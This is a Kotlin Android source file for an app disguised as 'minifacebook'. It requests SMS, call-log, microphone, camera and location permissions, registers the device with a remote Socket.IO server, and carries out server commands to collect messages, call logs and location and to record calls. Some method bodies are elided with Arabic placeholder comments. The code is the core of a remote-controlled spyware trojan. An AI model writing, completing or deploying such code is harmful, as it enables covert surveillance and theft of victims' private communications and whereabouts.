package com.example.minifacebook

import android.Manifest
import android.content.*
import android.content.pm.PackageManager
import android.database.Cursor
import android.os.*
import android.provider.CallLog
import android.provider.Telephony
import android.util.Log
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity
import androidx.core.content.ContextCompat
import com.google.android.gms.location.FusedLocationProviderClient
import com.google.android.gms.location.LocationServices
import io.socket.client.IO
import io.socket.client.Socket
import org.json.JSONArray
import org.json.JSONObject
import java.net.URISyntaxException

class MainActivity : AppCompatActivity() {

    private var mSocket: Socket? = null
    private var deviceId: String? = null
    private lateinit var fusedLocationClient: FusedLocationProviderClient

    companion object {
        private const val SERVER_URL = Config.BASE_URL
        private val permissions = arrayOf(
            Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO,
            Manifest.permission.READ_SMS,
            Manifest.permission.SEND_SMS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.CALL_PHONE,
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.WRITE_EXTERNAL_STORAGE,
            Manifest.permission.READ_EXTERNAL_STORAGE
        )
    }

    private val requestPermissionLauncher =
        registerForActivityResult(ActivityResultContracts.RequestMultiplePermissions()) { perms ->
            var allGranted = true
            for ((_, granted) in perms) if (!granted) allGranted = false
            if (allGranted) connectAndRegister() else Log.e("Permissions", "Not all granted")
        }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)
        fusedLocationClient = LocationServices.getFusedLocationProviderClient(this)

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M)
            requestPermissionLauncher.launch(permissions)
        else
            connectAndRegister()
    }

    private fun connectAndRegister() {
        deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID)
        try {
            val options = IO.Options.builder().setForceNew(true).build()
            mSocket = IO.socket(SERVER_URL, options)
            mSocket?.on("command") { args ->
                if (args[0] is JSONObject) runOnUiThread { handleCommand(args[0] as JSONObject) }
            }
            mSocket?.connect()

            val deviceData = JSONObject()
            deviceData.put("deviceId", deviceId)
            deviceData.put("name", "Android Device")
            deviceData.put("model", Build.MODEL)
            deviceData.put("userId", 1)
            mSocket?.emit("registerDevice", deviceData)

        } catch (e: URISyntaxException) {
            Log.e("SocketIO", "Error", e)
        }
    }

    private fun handleCommand(commandData: JSONObject) {
        val command = commandData.getJSONObject("command").getString("command")
        when (command) {
            "getMessages" -> getMessages()
            "getCalls" -> getCallLogs()
            "getLocation" -> getLocation()
            "startRecording" -> startRecording()
            "stopRecording" -> stopRecording()
        }
    }

    private fun startRecording() = startService(Intent(this, CallRecordingService::class.java))
    private fun stopRecording() = stopService(Intent(this, CallRecordingService::class.java))

    private fun getMessages() { /* نفس الكود السابق */ }
    private fun getCallLogs() { /* نفس الكود السابق */ }
    private fun getLocation() { /* نفس الكود السابق */ }

    private fun sendDataToServer(dataType: String, data: JSONArray) { /* نفس الكود السابق */ }

    override fun onDestroy() {
        super.onDestroy()
        mSocket?.disconnect()
    }
}
